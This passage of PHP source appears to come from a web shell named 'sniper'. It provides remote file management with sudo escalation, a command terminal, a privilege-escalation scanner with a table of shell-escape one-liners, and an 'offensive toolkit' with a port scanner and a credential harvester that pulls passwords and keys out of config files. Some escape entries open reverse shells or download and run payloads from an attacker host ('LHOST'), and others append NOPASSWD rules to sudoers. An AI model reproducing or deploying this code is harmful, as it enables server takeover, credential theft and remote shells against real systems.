        header('Content-Length: ' . filesize($tmp));
        @readfile($tmp);
        @unlink($tmp);
        if ($stage !== '') rrmdir($stage);
        exit;
    }

    switch ($op) {
        case 'delete':
            $t_exists = file_exists($target) || (rootModeOn() && rootExists($target));
            if (!$t_exists) { setFlash('error', 'Target not found'); break; }
            if (rootModeOn()) {
                [$dlc] = sudoRun('rm -rf -- ' . escapeshellarg($target));
                $ok = ($dlc === 0);
            } else {
                $ok = is_dir($target) ? rrmdir($target) : @unlink($target);
            }
            setFlash($ok ? 'success' : 'error', $ok ? ('Deleted: ' . basename($target)) : 'Delete failed');
            break;

        case 'rename':
        case 'move':
            if ($target === '' || $dest === '') { setFlash('error', 'Missing source or destination'); break; }
            if (file_exists($dest)) { setFlash('error', 'Destination already exists: ' . basename($dest)); break; }
            if (rootModeOn()) {
                [$mvc] = sudoRun('mv -f -- ' . escapeshellarg($target) . ' ' . escapeshellarg($dest));
                $ok = ($mvc === 0);
            } else {
                $ok = @rename($target, $dest);
            }
            setFlash($ok ? 'success' : 'error',
                $ok ? (($op === 'rename' ? 'Renamed to ' : 'Moved to ') . basename($dest)) : ucfirst($op) . ' failed');
            break;

        case 'copy':
            if ($dest === '') { setFlash('error', 'Missing destination name'); break; }
            if (file_exists($dest)) { setFlash('error', 'Destination already exists: ' . basename($dest)); break; }
            if (rootModeOn()) {
                [$cpc] = sudoRun('cp -a -- ' . escapeshellarg($target) . ' ' . escapeshellarg($dest));
                if ($cpc === 0) sudoRun('chown -R ' . getmyuid() . ':' . getmygid() . ' -- ' . escapeshellarg($dest));
                $ok = ($cpc === 0);
            } else {
                $ok = is_dir($target) ? rcopy($target, $dest) : @copy($target, $dest);
            }
            setFlash($ok ? 'success' : 'error', $ok ? ('Copied to ' . basename($dest)) : 'Copy failed');
            break;

        case 'newfile':
            if ($target === '') { setFlash('error', 'Empty filename'); break; }
            $fp = rtrim($wd, '/') . '/' . basename($target);
            if (file_exists($fp)) { setFlash('error', 'Already exists: ' . basename($fp)); break; }
            if (rootModeOn()) {
                [$nfc] = sudoRun('touch -- ' . escapeshellarg($fp));
                $ok = ($nfc === 0);
            } else {
                $ok = @file_put_contents($fp, '') !== false;
            }
            setFlash($ok ? 'success' : 'error', $ok ? ('Created file ' . basename($fp)) : 'Create failed');
            break;

        case 'newfolder':
            if ($target === '') { setFlash('error', 'Empty folder name'); break; }
            $fp = rtrim($wd, '/') . '/' . basename($target);
            if (file_exists($fp)) { setFlash('error', 'Already exists: ' . basename($fp)); break; }
            if (rootModeOn()) {
                [$ndc] = sudoRun('mkdir -p -- ' . escapeshellarg($fp));
                $ok = ($ndc === 0);
            } else {
                $ok = @mkdir($fp, 0777, true);
            }
            setFlash($ok ? 'success' : 'error', $ok ? ('Created folder ' . basename($fp)) : 'mkdir failed');
            break;

        case 'zip':
            $zp = rtrim($wd, '/') . '/' . basename($target) . '.zip';
            if (file_exists($zp)) { setFlash('error', 'Archive already exists: ' . basename($zp)); break; }
            if (rootModeOn()) {
                $zstage = sys_get_temp_dir() . '/sniper_z_' . uniqid();
                @mkdir($zstage, 0700, true);
                $sp = $zstage . '/' . basename($target);
                $tmpzp = sys_get_temp_dir() . '/sniper_zout_' . uniqid() . '.zip';
                [$zc] = sudoRun('cp -a -- ' . escapeshellarg($target) . ' ' . escapeshellarg($sp));
                $ok = false;
                if ($zc === 0) {
                    sudoRun('chown -R ' . getmyuid() . ':' . getmygid() . ' -- ' . escapeshellarg($sp));
                    if (rzip($sp, $tmpzp)) {
                        [$mvc] = sudoRun('mv -f -- ' . escapeshellarg($tmpzp) . ' ' . escapeshellarg($zp));
                        $ok = ($mvc === 0);
                        if (!$ok) @unlink($tmpzp);
                    }
                }
                sudoRun('rm -rf -- ' . escapeshellarg($zstage));
            } else {
                $ok = rzip($target, $zp);
            }
            setFlash($ok ? 'success' : 'error', $ok ? ('Archived to ' . basename($zp)) : 'Zip failed');
            break;

        case 'unzip':
            if (strtolower(pathinfo($target, PATHINFO_EXTENSION)) !== 'zip') { setFlash('error', 'Not a .zip file'); break; }
            $ex = rtrim($wd, '/') . '/' . pathinfo($target, PATHINFO_FILENAME);
            if (file_exists($ex)) { setFlash('error', 'Extract folder already exists'); break; }
            if (rootModeOn()) {
                [$uzc, , $uze] = sudoRun('unzip -o -q ' . escapeshellarg($target) . ' -d ' . escapeshellarg($ex));
                if ($uzc === 0) {
                    sudoRun('chown -R ' . getmyuid() . ':' . getmygid() . ' -- ' . escapeshellarg($ex));
                    setFlash('success', "Extracted (root) to " . basename($ex));
                } else {
                    setFlash('error', stripos($uze, 'not found') !== false
                        ? 'unzip tool not found on server'
                        : 'Unzip failed (root)');
                }
            } elseif (!class_exists('ZipArchive')) {
                setFlash('error', 'ZipArchive extension not available');
            } else {
                $zip = new ZipArchive();
                if ($zip->open($target) === true) {
                    @$zip->extractTo($ex);
                    $count = $zip->numFiles;
                    $zip->close();
                    setFlash('success', "Extracted {$count} entries to " . basename($ex));
                } else {
                    setFlash('error', 'Cannot open archive');
                }
            }
            break;

        case 'batch_delete':
            $targets = json_decode($_POST['targets_json'] ?? '', true) ?: [];
            $okN = 0; $failN = 0;
            foreach ($targets as $tp) {
                if (!is_string($tp) || !$guard($tp)) { $failN++; continue; }
                if (!file_exists($tp) && !(rootModeOn() && rootExists($tp))) { $failN++; continue; }
                if (rootModeOn()) {
                    sudoRun('rm -rf -- ' . escapeshellarg($tp))[0] === 0 ? $okN++ : $failN++;
                } else {
                    (is_dir($tp) ? rrmdir($tp) : @unlink($tp)) ? $okN++ : $failN++;
                }
            }
            setFlash($okN ? 'success' : 'error',
                "Deleted {$okN} item(s)" . ($failN ? ", {$failN} failed" : ''));
            break;
    }
    prgBack($wd);
}

// ==================== UPLOAD (multi-file) ====================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['upload_input'])) {
    $up_wd = trim($_POST['up_work_dir'] ?? getcwd());
    $names = (array)$_FILES['upload_input']['name'];
    $okN = 0; $failN = 0; $lastErr = '';
    foreach ($names as $i => $nm) {
        if ($_FILES['upload_input']['error'][$i] !== UPLOAD_ERR_OK) { $failN++; $lastErr = 'code ' . $_FILES['upload_input']['error'][$i]; continue; }
        if ((int)$_FILES['upload_input']['size'][$i] > 10 * 1024 * 1024) { $failN++; $lastErr = basename($nm) . ' >10MB'; continue; }
        if (!is_uploaded_file($_FILES['upload_input']['tmp_name'][$i])) { $failN++; continue; }
        $dest = rtrim($up_wd, '/') . '/' . basename($nm);
        if (file_exists($dest) || (rootModeOn() && rootExists($dest))) { $failN++; $lastErr = basename($nm) . ' exists'; continue; }
        if (rootModeOn() && !@move_uploaded_file($_FILES['upload_input']['tmp_name'][$i], $dest)) {
            [$uvc, , $uve] = sudoRun('mv -f -- ' . escapeshellarg($_FILES['upload_input']['tmp_name'][$i]) . ' ' . escapeshellarg($dest));
            if ($uvc === 0 && $uve !== '__AUTH__') $okN++;
            else { $failN++; $lastErr = basename($nm); }
        } elseif (@move_uploaded_file($_FILES['upload_input']['tmp_name'][$i], $dest)) {
            $okN++;
        } else {
            $failN++; $lastErr = basename($nm);
        }
    }
    if ($okN || $failN) {
        setFlash($failN && !$okN ? 'error' : 'success',
            "Uploaded {$okN} file(s)" . ($failN ? ", {$failN} failed" : '') . ($lastErr ? " [{$lastErr}]" : ''));
    }
    prgBack($up_wd);
}

// ==================== ROOT MODE UNLOCK / LOCK ====================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['root_op'])) {
    $rw = trim($_POST['work_dir'] ?? getcwd());
    if ($_POST['root_op'] === 'unlock') {
        $_SESSION['sniper_sudo'] = (string)($_POST['root_password'] ?? '');
        $_SESSION['sniper_sudo_time'] = time();
        [$rc, , $re] = sudoRun('true');
        if ($rc === 0 && $re !== '__AUTH__') {
            setFlash('success', 'ROOT MODE ENABLED — elevated file operations active');
        } else {
            unset($_SESSION['sniper_sudo'], $_SESSION['sniper_sudo_time']);
            setFlash('error', 'Wrong sudo password — Root Mode NOT enabled');
        }
    } else {
        unset($_SESSION['sniper_sudo'], $_SESSION['sniper_sudo_time']);
        setFlash('success', 'Root Mode disabled');
    }
    prgBack($rw);
}

// ==================== AJAX REALTIME STATS ====================
if (isset($_GET['ajax_stats'])) {
    header('Content-Type: application/json');
    $ld = function_exists('sys_getloadavg') ? sys_getloadavg() : [0, 0, 0];
    $ut = @file_exists('/proc/uptime') ? (float)explode(' ', @file_get_contents('/proc/uptime'))[0] : 0;
    echo json_encode([
        'load'       => round($ld[0], 2),
        'mem_usage'  => memory_get_usage(true),
        'mem_peak'   => memory_get_peak_usage(true),
        'uptime_sec' => (int)$ut,
        'time'       => date('H:i:s'),
    ]);
    exit;
}

// ==================== AJAX: FOLDER SIZE ====================
if (isset($_GET['ajax_dirsize'])) {
    header('Content-Type: application/json');
    $dp = $_GET['ajax_dirsize'];
    $size = 0; $count = 0; $truncated = false;
    if (is_dir($dp)) {
        try {
            $it = new RecursiveIteratorIterator(
                new RecursiveDirectoryIterator($dp, FilesystemIterator::SKIP_DOTS)
            );
            foreach ($it as $f) {
                if ($count >= 50000) { $truncated = true; break; }
                $size += $f->getSize(); $count++;
            }
        } catch (Exception $e) { /* permission gaps */ }
    } elseif (rootModeOn() && rootExists($dp, '-d')) {
        [$sc, $so] = sudoRun('du -sb -- ' . escapeshellarg($dp) . ' 2>/dev/null');
        if ($sc === 0) $size = (int)trim(explode("\t", trim($so))[0]);
        [$fc, $fo] = sudoRun('find ' . escapeshellarg($dp) . ' -type f 2>/dev/null | wc -l');
        if ($fc === 0) $count = (int)trim($fo);
        if ($count > 50000) { $count = 50000; $truncated = true; }
    }
    echo json_encode(['path' => $dp, 'size' => $size, 'files' => $count, 'truncated' => $truncated]);
    exit;
}

// ==================== AJAX: DUPLICATE FINDER ====================
if (isset($_GET['ajax_dupes'])) {
    header('Content-Type: application/json');
    $dd = realpath($_GET['ajax_dupes'] ?? '') ?: '';
    $groups = [];
    $map = []; $scanned = 0;
    if ($dd && is_dir($dd)) {
        try {
            $it = new RecursiveIteratorIterator(
                new RecursiveDirectoryIterator($dd, FilesystemIterator::SKIP_DOTS),
                RecursiveIteratorIterator::LEAVES_ONLY
            );
            foreach ($it as $f) {
                if ($scanned++ >= 4000) break;
                if ($it->getDepth() > 4) continue;
                $fp = $f->getPathname();
                if (!$f->isFile()) continue;
                $sz = $f->getSize();
                if ($sz === 0) continue;
                $key = strtolower($f->getFilename()) . '|' . $sz;
                if (!isset($map[$key])) $map[$key] = [];
                $map[$key][] = str_replace('\\', '/', $fp);
            }
        } catch (Exception $e) { /* skip unreadable */ }
    }
    foreach ($map as $paths) {
        if (count($paths) > 1) {
            $gsz = is_readable($paths[0]) ? (int)filesize($paths[0]) : 0;
            $groups[] = ['count' => count($paths), 'size' => $gsz, 'paths' => $paths];
        }
    }
    usort($groups, fn($a, $b) => $b['count'] - $a['count']);
    echo json_encode(['dir' => $dd, 'groups' => array_slice($groups, 0, 100), 'total_groups' => count($groups)]);
    exit;
}
// ==================== AJAX: PRIVESC SCAN (READ-ONLY) ====================
if (isset($_GET['ajax_privesc'])) {
    header('Content-Type: application/json; charset=utf-8');

    $safe_run = function($cmd) {
        $spec = [0 => ["pipe","r"], 1 => ["pipe","w"], 2 => ["pipe","w"]];
        $p = @proc_open($cmd . ' 2>/dev/null', $spec, $pipes);
        if (!is_resource($p)) return '';
        fclose($pipes[0]);
        $out = (string)stream_get_contents($pipes[1]);
        fclose($pipes[1]); fclose($pipes[2]); proc_close($p);
        return trim($out);
    };
    $run = function($cmd) use ($safe_run) {
        if (rootModeOn()) {
            [$c, $o] = sudoRun($cmd);
            return ($c === 0) ? trim($o) : $safe_run($cmd);
        }
        return $safe_run($cmd);
    };

    $gtfobins = [
        'find'    => 'find . -exec /bin/sh -p \\; -quit',
        'vim'     => 'vim -c \':!sh\' -c \':q\'',
        'vi'      => 'vi -c \':!sh\' -c \':q\'',
        'nano'    => 'nano then Ctrl+R Ctrl+X type sh',
        'less'    => 'less /etc/shadow then type !sh',
        'more'    => 'more /etc/shadow then type !sh',
        'man'     => 'man man then type !sh',
        'awk'     => 'awk \'BEGIN {system("/bin/sh -p")}\'',
        'gawk'    => 'gawk \'BEGIN {system("/bin/sh -p")}\'',
        'sed'     => 'sed -n \'1e /bin/sh -p\' /dev/null',
        'python'  => 'python -c \'import os; os.execl("/bin/sh","sh","-p")\'',
        'python3' => 'python3 -c \'import os; os.execl("/bin/sh","sh","-p")\'',
        'perl'    => 'perl -e \'exec "/bin/sh";\'',
        'php'     => 'php -r \'exec("/bin/sh -p");\'',
        'ruby'    => 'ruby -e \'exec "/bin/sh -p"\'',
        'lua'     => 'lua -e \'os.execute("/bin/sh -p")\'',
        'node'    => 'node -e \'require("child_process").execSync("/bin/sh -p",{stdio:"inherit"})\'',
        'bash'    => 'bash -p',
        'dash'    => 'dash -p',
        'sh'      => 'Already a shell - run with -p',
        'nc'      => 'nc -e /bin/sh LHOST LPORT',
        'ncat'    => 'ncat -e /bin/sh LHOST LPORT',
        'nmap'    => 'nmap --interactive then !sh',
        'tar'     => 'tar cf /dev/null x --checkpoint=1 --checkpoint-action=exec=/bin/sh',
        'cp'      => 'cp /bin/sh /tmp/.pwn; chmod u+s /tmp/.pwn; /tmp/.pwn',
        'wget'    => 'wget http://LHOST/sh -O /tmp/.pwn; chmod +x /tmp/.pwn; /tmp/.pwn',
        'curl'    => 'curl http://LHOST/sh -o /tmp/.pwn; chmod +x /tmp/.pwn; /tmp/.pwn',
        'dd'      => 'dd if=/bin/sh of=/tmp/.pwn; chmod +x /tmp/.pwn; /tmp/.pwn',
        'gcc'     => 'echo \'int main(){setuid(0);system("/bin/sh");}\' > /tmp/x.c; gcc -o /tmp/.x /tmp/x.c; /tmp/.x',
        'make'    => 'make -s --eval=x:\;\\;/bin/sh',
        'gdb'     => 'gdb -q then (gdb) !sh',
        'tee'     => 'echo "user ALL=(ALL) NOPASSWD:ALL" | tee -a /etc/sudoers',
        'pkexec'  => 'CVE-2021-4034 PwnKit - search exploit-db',
        'sudo'    => 'sudo /bin/sh (needs password)',
        'su'      => 'su root (needs password)',
        'passwd'  => 'sudo passwd root (change root password)',
        'at'      => 'echo "/bin/sh -p" | at now',
        'crontab' => 'crontab -e (modify root cron)',
        'tcpdump' => 'tcpdump -ln -i eth0 -w /dev/null -W1 -G1 -z /tmp/.pwn',
        'mount'   => 'mount -o bind /bin/sh /tmp/.pwn (filesystem mod)',
        'env'     => 'env (check for secrets)',
        'ftp'     => 'ftp then !sh',
    ];

    $kernel_cves = [
        ['cve' => 'CVE-2021-4034', 'name' => 'PwnKit (pkexec)', 'affected' => 'All kernels 2009-2022', 'diff' => 'Easy'],
        ['cve' => 'CVE-2022-0847', 'name' => 'DirtyPipe', 'affected' => '5.8 to 5.16.11', 'diff' => 'Easy'],
        ['cve' => 'CVE-2021-3493', 'name' => 'OverlayFS', 'affected' => 'Ubuntu 20.04 specific', 'diff' => 'Medium'],
        ['cve' => 'CVE-2016-5195', 'name' => 'DirtyCow', 'affected' => '2.6.22 to 4.8.3', 'diff' => 'Medium'],
        ['cve' => 'CVE-2019-13272', 'name' => 'PTRACE_TRACEME', 'affected' => '4.10 to 5.1', 'diff' => 'Medium'],
        ['cve' => 'CVE-2023-0386', 'name' => 'OverlayFS v2', 'affected' => '5.11 to 6.2', 'diff' => 'Hard'],
    ];

    $result = [];

    // 1. User & System
    $result['user'] = [
        'id'       => $run('id') ?: 'unknown',
        'kernel'   => php_uname('r'),
        'os'       => php_uname('s') . ' ' . php_uname('v'),
        'hostname' => gethostname() ?: 'unknown',
        'php_user' => function_exists('posix_getpwuid') ? (@posix_getpwuid(posix_getuid())['name'] ?? 'unknown') : get_current_user(),
    ];

    // 2. SUID
    $suid_raw = $run('find / -perm -4000 -type f 2>/dev/null | sort | head -80');
    $suid_parsed = [];
    foreach (array_filter(explode("\n", $suid_raw)) as $bin) {
        $name = basename($bin);
        $suid_parsed[] = [
            'path' => $bin, 'name' => $name,
            'exploit' => $gtfobins[$name] ?? null,
            'gtfo' => isset($gtfobins[$name]),
        ];
    }
    $result['suid'] = $suid_parsed;

    // 3. SGID
    $sgid_raw = $run('find / -perm -2000 -type f 2>/dev/null | sort | head -60');
    $sgid_parsed = [];
    foreach (array_filter(explode("\n", $sgid_raw)) as $bin) {
        $name = basename($bin);
        $sgid_parsed[] = [
            'path' => $bin, 'name' => $name,
            'exploit' => $gtfobins[$name] ?? null,
            'gtfo' => isset($gtfobins[$name]),
        ];
    }
    $result['sgid'] = $sgid_parsed;

    // 4. Sudo rights
    $result['sudo'] = $safe_run('sudo -n -l 2>&1') ?: 'not available';

    // 5. Cron jobs
    $cron_paths = ['/etc/crontab', '/etc/cron.d', '/var/spool/cron', '/var/spool/cron/crontabs'];
    $cron_data = [];
    foreach ($cron_paths as $cp) {
        if (is_file($cp) && is_readable($cp)) {
            $cron_data[] = [
                'path' => $cp,
                'content' => @file_get_contents($cp) ?: '',
                'writable' => is_writable($cp),
            ];
        } elseif (is_dir($cp)) {
            foreach (@scandir($cp) ?: [] as $item) {
                if ($item === '.' || $item === '..') continue;
                $fp = $cp . '/' . $item;
                if (is_file($fp) && is_readable($fp)) {
                    $cron_data[] = [
                        'path' => $fp,
                        'content' => @file_get_contents($fp) ?: '',
                        'writable' => is_writable($fp),
                    ];
                }
            }
        } elseif (rootModeOn()) {
            [$rc, $ro] = sudoRun('cat ' . escapeshellarg($cp) . ' 2>/dev/null');
            if ($rc === 0 && trim($ro) !== '') {
                [, $wr] = sudoRun('test -w ' . escapeshellarg($cp) . ' && echo yes || echo no');
                $cron_data[] = [
                    'path' => $cp,
                    'content' => $ro,
                    'writable' => trim($wr) === 'yes',
                ];
            }
        }
    }
    $result['cron'] = $cron_data;

    // 6. SSH Keys
    $ssh_keys = [];
    $ssh_raw = $run('find /home /root /etc/ssh \( -name "id_rsa" -o -name "id_ed25519" -o -name "id_ecdsa" -o -name "authorized_keys" -o -name "ssh_host_rsa_key" \) 2>/dev/null | head -30');
    foreach (array_filter(explode("\n", $ssh_raw)) as $key) {
        $ssh_keys[] = ['path' => $key, 'readable' => is_readable($key)];
    }
    $result['ssh_keys'] = $ssh_keys;

    // 7. Writable critical paths
    $critical_paths = ['/etc/passwd', '/etc/shadow', '/etc/sudoers', '/etc/crontab', '/etc/hosts', '/etc/ssh/sshd_config', '/root', '/var/www', '/opt', '/usr/local/bin'];
    $writable_critical = [];
    foreach ($critical_paths as $cp) {
        $is_w = @is_writable($cp);
        if ($is_w === false && rootModeOn()) {
            [, $wr] = sudoRun('test -w ' . escapeshellarg($cp) . ' && echo yes || echo no');
            $is_w = trim($wr) === 'yes';
        }
        if ($is_w) {
            if ($cp === '/etc/passwd') $danger = 'CRITICAL: can add root user';
            elseif ($cp === '/etc/shadow') $danger = 'CRITICAL: can crack passwords';
            elseif ($cp === '/etc/sudoers') $danger = 'CRITICAL: can grant NOPASSWD';
            elseif ($cp === '/etc/crontab') $danger = 'HIGH: can add root cron';
            else $danger = 'MEDIUM: writable system path';
            $writable_critical[] = ['path' => $cp, 'danger' => $danger];
        }
    }
    $result['writable_critical'] = $writable_critical;

    // 8. Capabilities
    $caps_raw = $run('getcap -r / 2>/dev/null | head -30');
    $caps_parsed = [];
    foreach (array_filter(explode("\n", $caps_raw)) as $line) {
        if (preg_match('/^(.+?)\s+=\s+(.+)$/', $line, $m)) {
            $caps_parsed[] = ['path' => trim($m[1]), 'caps' => $m[2]];
        }
    }
    $result['capabilities'] = $caps_parsed;

    // 9. Docker
    $result['docker'] = [
        'socket' => @file_exists('/var/run/docker.sock'),
        'group' => strpos($run('id'), 'docker') !== false,
    ];

    // 10. Config files
    $cfg_roots = '/var/www /opt /home /etc/mysql ' . escapeshellarg(getcwd());
    $config_raw = $run('find ' . $cfg_roots . ' -maxdepth 4 \( -name "wp-config.php" -o -name "configuration.php" -o -name ".env" -o -name "config.php" -o -name "database.php" -o -name "my.cnf" -o -name "settings.php" \) 2>/dev/null | head -25');
    $config_files = [];
    $seen_cfg = [];
    foreach (array_filter(explode("\n", $config_raw)) as $cf) {
        $cf = trim($cf);
        if ($cf === '' || isset($seen_cfg[$cf])) continue;
        $seen_cfg[$cf] = true;
        $config_files[] = ['path' => $cf, 'readable' => is_readable($cf)];
    }
    $result['config_files'] = $config_files;

    // 11. Kernel
    $result['kernel'] = ['version' => php_uname('r'), 'cves' => $kernel_cves];

    // 12. History files
    $hist_raw = $run('find /home /root ' . escapeshellarg(getcwd()) . ' -maxdepth 4 \( -name ".bash_history" -o -name ".mysql_history" -o -name ".zsh_history" -o -name ".python_history" \) 2>/dev/null | head -20');
    $history_files = [];
    $seen_hist = [];
    foreach (array_filter(explode("\n", $hist_raw)) as $hf) {
        $hf = trim($hf);
        if ($hf === '' || isset($seen_hist[$hf])) continue;
        $seen_hist[$hf] = true;
        $history_files[] = ['path' => $hf, 'readable' => is_readable($hf)];
    }
    $result['history_files'] = $history_files;

    echo json_encode($result);
    exit;
}
// ==================== AJAX: TERMINAL EXEC (single-pane terminal) ====================
if (($_GET['ajax'] ?? '') === 'term_exec' && $_SERVER['REQUEST_METHOD'] === 'POST') {
    header('Content-Type: application/json; charset=utf-8');
    $tin = json_decode((string)file_get_contents('php://input'), true);
    if (!is_array($tin)) { echo json_encode(['ok' => false, 'error' => 'bad payload']); exit; }
    $t_cmd  = (string)($tin['command'] ?? '');
    $t_wd   = (string)($tin['work_dir'] ?? '');
    $t_hide = !empty($tin['show_hidden']);
    if (trim($t_cmd) === '') { echo json_encode(['ok' => true, 'output' => '', 'cwd' => $t_wd, 'viewer' => null]); exit; }
    if ($t_wd === '' || !(is_dir($t_wd) || (rootModeOn() && rootExists(rtrim($t_wd, '/'), '-d')))) {
        echo json_encode(['ok' => false, 'error' => 'invalid directory']);
        exit;
    }
    @chdir($t_wd);
    [$t_dirs, $t_files] = sniperRefreshListing($t_wd, $t_hide);
    $t_out    = sniperExec($t_cmd, $t_wd, $t_dirs, $t_files, $t_hide);
    $t_viewer = null;
    if (preg_match('/^__SNIPER_VIEW__(.+)$/m', $t_out, $vm)) {
        $t_viewer = json_decode(trim($vm[1]), true);
        $t_out = preg_replace('/^__SNIPER_VIEW__.+\n?/m', '', $t_out);
    }
    echo json_encode(['ok' => true, 'output' => $t_out, 'cwd' => $t_wd, 'viewer' => $t_viewer]);
    exit;
}

// ==================== ARMORY HELPERS ====================
if (!function_exists('ports_unique')) {
    function ports_unique(array $ports): array {
        $seen = []; $out = [];
        foreach ($ports as $p) { if (!isset($seen[$p])) { $seen[$p] = 1; $out[] = $p; } }
        return $out;
    }
}
if (!function_exists('formatBytesHelper')) {
    function formatBytesHelper(int $b): string {
        if ($b < 1024) return "{$b} B";
        if ($b < 1048576) return round($b / 1024, 1) . ' KB';
        if ($b < 1073741824) return round($b / 1048576, 1) . ' MB';
        return round($b / 1073741824, 2) . ' GB';
    }
}

// ==================== AJAX: ARMORY (offensive toolkit) ====================
if (($_GET['ajax'] ?? '') === 'armory' && $_SERVER['REQUEST_METHOD'] === 'POST') {
    header('Content-Type: application/json; charset=utf-8');
    @set_time_limit(120);
    $arm_in = json_decode((string)file_get_contents('php://input'), true);
    if (!is_array($arm_in)) { echo json_encode(['ok' => false, 'error' => 'bad payload']); exit; }
    $tool    = (string)($arm_in['tool'] ?? '');
    $P       = is_array($arm_in['params'] ?? null) ? $arm_in['params'] : [];
    $confirm = !empty($arm_in['confirm']);

    $armP = function (string $k, string $def = '') use ($P): string {
        return trim((string)($P[$k] ?? $def));
    };
    $armSafe = function (string $cmd): string {
        if (!function_exists('proc_open')) return '';
        $spec = [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
        $p = @proc_open($cmd . ' 2>&1', $spec, $pipes);
        if (!is_resource($p)) return '';
        fclose($pipes[0]);
        $out = (string)stream_get_contents($pipes[1]);
        fclose($pipes[1]); fclose($pipes[2]);
        proc_close($p);
        return $out;
    };
    $armRun = function (string $cmd) use ($armSafe): array {
        if (rootModeOn()) {
            [$c, $o, $e] = sudoRun($cmd);
            if ($c === 0) return [0, $o];
            $sf = $armSafe($cmd);
            return ($sf !== '') ? [0, $sf] : [$c, ($o !== '' ? $o : $e)];
        }
        return [0, $armSafe($cmd)];
    };
    $armDone = function ($data, array $extra = []) {
        if (is_array($data)) $data = json_encode($data);
        $data = (string)$data;
        if (function_exists('mb_convert_encoding')) $data = mb_convert_encoding($data, 'UTF-8', 'UTF-8');
        if (strlen($data) > 120000) $data = substr($data, 0, 120000) . "\n... [truncated at 120KB]";
        echo json_encode(array_merge(['ok' => true, 'data' => $data], $extra)); exit;
    };
    $armErr = function (string $m) {
        echo json_encode(['ok' => false, 'error' => $m]); exit;
    };
    $armAsk = function (array $details) {
        echo json_encode(['ok' => false, 'confirm_required' => true, 'details' => $details]); exit;
    };

    if (class_exists('mysqli')) @mysqli_report(MYSQLI_REPORT_OFF); // PHP8+: errors as false, not exceptions

    switch ($tool) {

    // ---- 1. PORT SCANNER ----
    case 'portscan': {
        $host = $armP('host', '127.0.0.1');
        if ($host === '' || !preg_match('/^[a-zA-Z0-9._:\-]+$/', $host)) $armErr('invalid host');
        $custom = $armP('ports');
        $common = [21,22,23,25,53,80,110,111,135,139,143,443,445,993,995,1433,1521,2049,2375,2376,
                   3000,3306,3389,4444,4848,5000,5432,5601,5900,5984,6379,6443,7001,7077,8080,8081,
                   8443,8888,9000,9090,9200,9300,9999,10000,11211,15672,27017,28017,50000];
        $ports = [];
        if ($custom !== '') {
            foreach (preg_split('/[\s,]+/', $custom) as $pp) {
                if (preg_match('/^(\d+)-(\d+)$/', $pp, $m)) {
                    for ($i = max(1, (int)$m[1]); $i <= min(65535, (int)$m[2]); $i++) {
                        if (count($ports) >= 300) break 2;
                        $ports[] = $i;
                    }
                } elseif (preg_match('/^\d+$/', $pp) && (int)$pp > 0 && (int)$pp <= 65535) {
                    $ports[] = (int)$pp;
                }
            }
            if (count($ports) > 300) $armErr('max 300 ports per scan');
            if (count($ports) === 0) $ports = $common;
        } else {
            $ports = $common;
        }
        $ip = @gethostbyname($host);
        $out = "PORT SCAN — target: {$host} ({$ip})\nports probed: " . count(array_unique($ports)) . " · timeout 0.8s/port\n" . str_repeat('-', 58) . "\n";
        $open = [];
        foreach (ports_unique($ports) as $port) {
            $t0 = microtime(true);
            $fp = @fsockopen($ip, $port, $errno, $errstr, 0.8);
            if (is_resource($fp)) { $ms = round((microtime(true) - $t0) * 1000); $open[] = [$port, $ms]; fclose($fp); }
        }
        $svc = [21=>'ftp',22=>'ssh',23=>'telnet',25=>'smtp',53=>'dns',80=>'http',110=>'pop3',111=>'rpcbind',
                135=>'msrpc',139=>'netbios',143=>'imap',443=>'https',445=>'smb',993=>'imaps',995=>'pop3s',
                1433=>'mssql',1521=>'oracle',2049=>'nfs',2375=>'docker',2376=>'docker-tls',3000=>'node/grafana',
                3306=>'mysql',3389=>'rdp',4444=>'metasploit',4848=>'glassfish',5000=>'upnp/flask',5432=>'postgresql',
                5601=>'kibana',5900=>'vnc',5984=>'couchdb',6379=>'redis',6443=>'k8s-api',7001=>'weblogic',
                7077=>'influxdb',8080=>'http-alt',8081=>'http-alt2',8443=>'https-alt',8888=>'http-alt3',
                9000=>'sonar/minio',9090=>'prometheus',9200=>'elasticsearch',9300=>'es-cluster',9999=>'http-alt4',
                10000=>'webmin',11211=>'memcached',15672=>'rabbitmq-mgmt',27017=>'mongodb',28017=>'mongodb-web',50000=>'db2'];
        if (count($open) === 0) {
            $out .= "\n[x] No open ports found in probed set.\n";
        } else {
            $out .= sprintf("%-8s %-8s %-16s %s\n", 'PORT', 'STATE', 'SERVICE', 'LATENCY');
            foreach ($open as [$p, $ms]) {
                $out .= sprintf("%-8s %-8s %-16s %dms\n", $p, 'OPEN', $svc[$p] ?? 'unknown', $ms);
            }
            $out .= str_repeat('-', 58) . "\n[+] " . count($open) . " open port(s) found\n";
        }
        $armDone($out);
    }

    // ---- 2. CREDENTIAL HARVESTER ----
    case 'credharvest': {
        $start = $armP('path', getcwd());
        if ($start === '') $start = getcwd();
        if (!is_dir($start) && !rootExists($start, '-d')) $armErr('invalid start directory');
        $names = 'wp-config\.php|config\.php|configuration\.php|settings\.php|database\.php|db\.php|dbconnect\.php|'
               . 'config\.inc\.php|connect\.php|conn\.php|constants\.php|appsettings\.json|web\.config|\.env$|'
               . 'settings\.py|local_settings\.py|secrets\.(yml|yaml)|credentials\.(yml|yaml|json)|'
               . 'passwords?\.txt|passwd\.txt|shadow|htpasswd|id_rsa|id_ed25519|authorized_keys|\.npmrc|\.netrc|'
               . '\.my\.cnf|\.pgpass|aws.?$|credentials$|service-account[^/]*\.json|\.pem$';
        [$c, $o] = $armRun('find ' . escapeshellarg($start) . ' -maxdepth 6 -type f -regextype posix-extended -regex ".*(' . $names . ')" 2>/dev/null | head -200');
        $found = array_values(array_filter(array_map('trim', explode("\n", (string)$o))));
        $out = "CREDENTIAL HARVESTER — scanning: {$start}\n" . str_repeat('-', 58) . "\n";
        if (count($found) === 0) { $out .= "\n[x] No credential/config files matched.\n"; $armDone($out); }
        $out .= "[*] " . count($found) . " candidate file(s) found. Reading + regex scan...\n\n";
        $rx = '/(password|passwd|pwd|secret|api[_\-]?key|apikey|auth[_\-]?token|access[_\-]?token|private[_\-]?key|'
            . 'db[_\-]?pass|smtp[_\-]?pass|admin[_\-]?pass|client[_\-]?secret)[a-z_]*[\'"]?\s*[,=:]\s*[\'"]?([^\s\'",;)}]{4,})/i';
        $hits = 0;
        foreach ($found as $f) {
            $content = @file_get_contents($f);
